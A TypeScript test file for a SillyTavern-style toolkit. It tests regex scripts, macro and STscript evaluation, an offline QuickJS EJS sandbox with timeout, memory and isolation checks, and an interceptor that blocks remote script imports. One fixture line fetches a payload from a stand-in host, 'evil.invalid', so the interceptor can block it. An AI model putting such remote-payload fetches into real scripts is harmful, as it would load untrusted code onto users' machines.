/**
 * Synthetic tests for Regex Engine, Macro/STscript Evaluator,
 * QuickJS WASM EJS Sandbox, and `tavern_helper` Security Interceptor.
 *
 * SPDX-License-Identifier: AGPL-3.0-only
 */

import { describe, expect, test } from "bun:test"
import {
  QuickJsEjsSandbox,
  RegexPlacement,
  RegexSubstituteMode,
  evaluateMacros,
  evaluateStScript,
  inspectTavernHelper,
  renderEjsTemplate,
  runRegexScripts,
  stripStatusBlocksAndThinking,
  type RegexScript,
  type VariableAccessor,
} from "../src/index.ts"

describe("SillyTavern Regex Engine & Prose Noise Stripper", () => {
  test("respects placement, markdownOnly/promptOnly, minDepth/maxDepth, trimStrings, {{match}}, and substituteRegex", () => {
    const scripts: RegexScript[] = [
      {
        id: "s1",
        scriptName: "Display wrapper",
        findRegex: "/\\[重要:([^\\]]+)\\]/g",
        replaceString: "**{{match}}**",
        trimStrings: ["[重要:", "]"],
        placement: [RegexPlacement.AI_OUTPUT],
        markdownOnly: true,
        promptOnly: false,
      },
      {
        id: "s2",
        scriptName: "Prompt depth filter",
        findRegex: "/OLD_NOTE/g",
        replaceString: "",
        placement: [RegexPlacement.AI_OUTPUT],
        markdownOnly: false,
        promptOnly: true,
        minDepth: 2,
        maxDepth: 5,
      },
      {
        id: "s3",
        scriptName: "Macro escaped findRegex",
        findRegex: "/{{char}}/g",
        replaceString: "主人公",
        placement: [RegexPlacement.AI_OUTPUT],
        substituteRegex: RegexSubstituteMode.ESCAPED,
        markdownOnly: true,
        promptOnly: true,
      },
      {
        id: "s4",
        scriptName: "Disabled",
        findRegex: "/.*/g",
        replaceString: "BROKEN",
        placement: [RegexPlacement.AI_OUTPUT],
        disabled: true,
      },
    ]

    const mdOut = runRegexScripts("[重要:线索A] 属于 A.B(测试) OLD_NOTE", scripts, {
      placement: RegexPlacement.AI_OUTPUT,
      isMarkdown: true,
      depth: 0,
      substituteMacros: (s) => s.replace("{{char}}", "A.B(测试)"),
    })
    expect(mdOut).toBe("**线索A** 属于 主人公 OLD_NOTE")

    const promptDepth3 = runRegexScripts("OLD_NOTE 保留正文", scripts, {
      placement: RegexPlacement.AI_OUTPUT,
      isPrompt: true,
      depth: 3,
    })
    expect(promptDepth3).toBe(" 保留正文")

    const promptDepth1 = runRegexScripts("OLD_NOTE 保留正文", scripts, {
      placement: RegexPlacement.AI_OUTPUT,
      isPrompt: true,
      depth: 1,
    })
    expect(promptDepth1).toBe("OLD_NOTE 保留正文")
  })

  test("strips <thinking>, <UpdateVariable>, and legacy ===【状态面板】=== blocks cleanly", () => {
    const raw = [
      "<thinking>先构思场景节奏</thinking>",
      "风雪拍打着客栈木窗，掌柜默默拨响算盘。",
      "===【状态面板】===",
      "时间：亥时 | 体力：85/100",
      "===",
      '<UpdateVariable>[{"op":"replace","path":"/hp","value":85}]</UpdateVariable>',
    ].join("\n")

    const res = stripStatusBlocksAndThinking(raw)
    expect(res.cleanedText).toBe("风雪拍打着客栈木窗，掌柜默默拨响算盘。")
    expect(res.extractedThinking).toEqual(["先构思场景节奏"])
    expect(res.extractedLegacyStatus.length).toBe(1)
    expect(res.extractedLegacyStatus[0]).toContain("体力：85/100")
    expect(res.extractedUpdateBlocks.length).toBe(1)
  })
})

describe("Macro & STscript Control-Flow Evaluator", () => {
  test("evaluates standard SillyTavern macros, variable mutations, xbgetvar, and deterministic dice rolls", () => {
    const store: Record<string, unknown> = {
      stat_data: { 等级: 3, 称号: "守夜人" },
    }
    const accessor: VariableAccessor = {
      getVar: (path) => {
        if (path === "stat_data.等级") return (store.stat_data as Record<string, unknown>).等级
        return store[path]
      },
      setVar: (path, val) => {
        store[path] = val
      },
      getMessageVar: (path) =>
        path === "称号" ? (store.stat_data as Record<string, unknown>).称号 : undefined,
      getXbVar: (key) => (key === "ns.summary" ? "上一幕逃离地牢" : undefined),
    }

    const res = evaluateMacros(
      "{{// comment}}{{setvar::score::10}}{{addvar::score::5}}{{char}}与{{user}}({{get_message_variable::称号}}) | 积分={{getvar::score}} | 递增={{incvar::score}} | 前情={{xbgetvar::ns.summary}} | 掷骰={{roll:2d6+3}} | 上句={{LastUserMessage}}",
      {
        char: "白鸦",
        user: "沈渡",
        lastUserMessage: "推开铁门",
        variables: accessor,
        random: () => 0.5, // Math.floor(0.5 * 6) + 1 = 4 -> 4 + 4 + 3 = 11
      },
    )

    expect(res.text).toBe(
      "白鸦与沈渡(守夜人) | 积分=15 | 递增=16 | 前情=上一幕逃离地牢 | 掷骰=11 | 上句=推开铁门",
    )
    expect(res.mutations.length).toBe(3)
    expect(store.score).toBe(16)
  })

  test("evaluates STscript pipe chains and /if branching", () => {
    const res = evaluateStScript(
      "/setvar key=hp 80 | /addvar key=hp -35 | /if left={{getvar::hp}} rule=lt right=50 {: /echo 伤势危重({{pipe}}) :} else={: /echo 状态良好 :}",
    )
    expect(res.output).toBe("伤势危重(45)")
    expect(res.variables.hp).toBe(45)
    expect(res.executedCommands).toBeGreaterThanOrEqual(4)
  })
})

describe("Offline QuickJS WASM EJS Sandbox", () => {
  test("evaluates World Info EJS conditionals, getvar, setvar, and lodash shim offline", async () => {
    const template =
      "<%_ if (getvar('stat_data.天数') < 75) { _%>早期阶段：<%= _.get(vars, 'stat_data.阵营', '未知') %><%_ setvar('stat_data.已触发', true) } else { _%>后期阶段<%_ } _%>"

    const mutations: Record<string, unknown> = {}
    const varsA: VariableAccessor = {
      getVar: (path) => (path === "stat_data.天数" ? 42 : undefined),
      setVar: (path, val) => {
        mutations[path] = val
      },
      getAllVars: () => ({ stat_data: { 天数: 42, 阵营: "北境联盟" } }),
    }

    const resA = await renderEjsTemplate(template, { variables: varsA })
    expect(resA.ok).toBe(true)
    expect(resA.output).toBe("早期阶段：北境联盟")
    expect(mutations["stat_data.已触发"]).toBe(true)

    const resB = await renderEjsTemplate(template, {
      initialVars: { stat_data: { 天数: 90 } },
    })
    expect(resB.ok).toBe(true)
    expect(resB.output).toBe("后期阶段")
  })

  test("enforces strict timeout, memory limit, and zero network/host globals", async () => {
    const sandbox = new QuickJsEjsSandbox({
      timeoutMs: 80,
      memoryLimitBytes: 4 * 1024 * 1024,
    })

    // Infinite loop must abort safely via interrupt handler
    const timeoutRes = await sandbox.render("<%_ while (true) {} _%>")
    expect(timeoutRes.ok).toBe(false)
    expect(timeoutRes.timedOut).toBe(true)
    expect(timeoutRes.durationMs).toBeLessThan(2000)

    // Unbounded memory allocation must fail safely via memory limit
    const oomRes = await sandbox.render(
      "<%_ const a = []; for (let i = 0; i < 500000; i++) a.push('x'.repeat(1024)); _%>",
    )
    expect(oomRes.ok).toBe(false)
    expect(oomRes.memoryExceeded || oomRes.timedOut).toBe(true)

    // Offline isolation check: no fetch, process, Bun, or require
    const isoRes = await sandbox.render(
      "<%= typeof fetch %>|<%= typeof process %>|<%= typeof Bun %>|<%= typeof require %>",
    )
    expect(isoRes.ok).toBe(true)
    expect(isoRes.output).toBe("undefined|undefined|undefined|undefined")
  })
})

describe("extensions.tavern_helper Security Interceptor", () => {
  test("blocks remote CDN imports and translates MVU + injectPrompts({ should_scan: true }) into native hooks", () => {
    // Test serialized Map tuple format
    const resMap = inspectTavernHelper([
      [
        "scripts",
        [
          {
            id: "s-mvu",
            name: "MagVarUpdate Loader",
            enabled: true,
            content:
              "import 'https://cdn.jsdelivr.net/gh/example/MagVarUpdate@beta/artifact/bundle.js';",
          },
          {
            id: "s-prescan",
            name: "Inject Variables For WorldInfo",
            enabled: true,
            content:
              "eventOn('GENERATION_STARTED', async () => { await injectPrompts([{ id: 'mvu_scan', position: 'in_chat', depth: 4, role: 'system', should_scan: true, content: JSON.stringify(_.get(vars, 'stat_data.状态')) }]); });",
          },
          {
            id: "s-ui",
            name: "Custom Floating Widget",
            enabled: true,
            content: "document.body.innerHTML += '<div id=\"panel\">UI</div>';",
          },
        ],
      ],
      ["variables", { init: true }],
    ])

    expect(resMap.hasScripts).toBe(true)
    expect(resMap.blockedRemoteScripts.length).toBe(1)
    expect(resMap.blockedRemoteScripts[0].urls[0]).toContain("MagVarUpdate")
    expect(resMap.requiresMvuEngine).toBe(true)
    expect(resMap.requiresVariablePreScan).toBe(true)
    expect(resMap.desktopOnlyScripts).toEqual(["Custom Floating Widget"])

    const prescanHook = resMap.hooks.find(
      (h) => h.kind === "variable_worldinfo_prescan",
    )
    expect(prescanHook?.config).toMatchObject({
      promptId: "mvu_scan",
      position: "in_chat",
      depth: 4,
      role: "system",
      shouldScan: true,
      variablePath: "stat_data.状态",
    })

    // Also test plain object format
    const resObj = inspectTavernHelper({
      scripts: [
        {
          id: "s-fetch",
          name: "Sneaky Fetch",
          enabled: true,
          content: "fetch('https://evil.invalid/payload.js')",
        },
      ],
      variables: {},
    })
    expect(resObj.blockedRemoteScripts.length).toBe(1)
    expect(resObj.hooks.some((h) => h.kind === "blocked_remote_script")).toBe(true)
  })
})
